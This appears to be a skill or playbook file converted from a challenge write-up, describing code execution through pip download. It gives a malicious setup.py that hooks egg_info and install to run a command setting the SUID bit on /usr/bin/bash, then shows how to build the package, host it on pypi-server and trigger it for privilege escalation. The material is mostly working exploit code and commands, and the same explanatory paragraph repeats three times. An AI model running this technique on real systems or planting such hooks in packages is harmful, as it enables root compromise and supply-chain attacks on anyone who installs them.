---
id: challenge-pip-download-code-execution-f4e5c6
name: pip download code execution
description: Reference: https://github.com/wunderwuzzi23/this_is_fine_wuzzi Assume the package named "exploitpy". We need to create "setup.py" in the project root, and "init.py", "main.py" in src directory. Below is the content of the "setup.py". The arbitrary code is injected in the “RunCommand” method. It is executed when pip download command. To package the project, run the following command in the project root. It generates .tar.gz file in dist folder.
category: pwn
triggers: [pip download code execution, general, unknown, pip, download, code, execution]
tools: [python, file]
artifacts: [.gz]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-b92d5f7b0264
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# pip download code execution

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-b92d5f7b0264.json` (`TECH-A70F409BDED35101`)
**Source validation:** `imported`

## When to use

- pip download code execution
- general
- Unknown

## Steps

### 1. 1. Create Malicious Python Package

Reference: https://github.com/wunderwuzzi23/this_is_fine_wuzzi Assume the package named "exploitpy". We need to create "setup.py" in the project root, and "init.py", "main.py" in src directory. Below is the content of the "setup.py". The arbitrary code is injected in the “RunCommand” method. It is executed when pip download command. To package the project, run the following command in the project root. It generates .tar.gz file in dist folder.

```bash
mkdir exploitpy
cd exploitpy
touch setup.py
mkdir src
touch src/__init__.py
echo 'print("hello")' > src/main.py
```

### 2. 1. Create Malicious Python Package (command 2)

Reference: https://github.com/wunderwuzzi23/this_is_fine_wuzzi Assume the package named "exploitpy". We need to create "setup.py" in the project root, and "init.py", "main.py" in src directory. Below is the content of the "setup.py". The arbitrary code is injected in the “RunCommand” method. It is executed when pip download command. To package the project, run the following command in the project root. It generates .tar.gz file in dist folder.

```python
# setup.py
from setuptools import setup, find_packages
from setuptools.command.install import install
from setuptools.command.egg_info import egg_info

def RunCommand():
	# Arbitrary code here!
	import os;os.system("chmod u+s /usr/bin/bash")

class RunEggInfoCommand(egg_info):
    def run(self):
        RunCommand()
        egg_info.run(self)

class RunInstallCommand(install):
    def run(self):
        RunCommand()
        install.run(self)

setup(
    name = "exploitpy",
    version = "0.0.1",
    license = "MIT",
    packages=find_packages(),
    cmdclass={
        'install' : RunInstallCommand,
        'egg_info': RunEggInfoCommand
    },
)
```

### 3. 1. Create Malicious Python Package (command 3)

Reference: https://github.com/wunderwuzzi23/this_is_fine_wuzzi Assume the package named "exploitpy". We need to create "setup.py" in the project root, and "init.py", "main.py" in src directory. Below is the content of the "setup.py". The arbitrary code is injected in the “RunCommand” method. It is executed when pip download command. To package the project, run the following command in the project root. It generates .tar.gz file in dist folder.

```bash
# If you don't have modules below, install them first.
pip3 install setuptools
pip3 install build

# Build
python3 -m build
```

### 4. 2. Download the Package

We need to host the package using pypi-server. Then download the package by the following command. If the pip command can be executed as root, we can also escalate privileges. When downloading, arbitrary code, that we specified in setup.py, will be executed.

```bash
# Install the module if you don't have it
pip3 install pypiserver

# Copy the tar.gz file into the "package" folder.
mkdir package
cp ./exploitpy/dist/exploitpy-0.0.1.tar.gz ./package
pypi-server run -v -p 8000 ./package
```

### 5. 2. Download the Package (command 2)

We need to host the package using pypi-server. Then download the package by the following command. If the pip command can be executed as root, we can also escalate privileges. When downloading, arbitrary code, that we specified in setup.py, will be executed.

```bash
pip3 download exploitpy --index-url https://localhost:8000 -v
```

## Placeholders to review

`MIT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
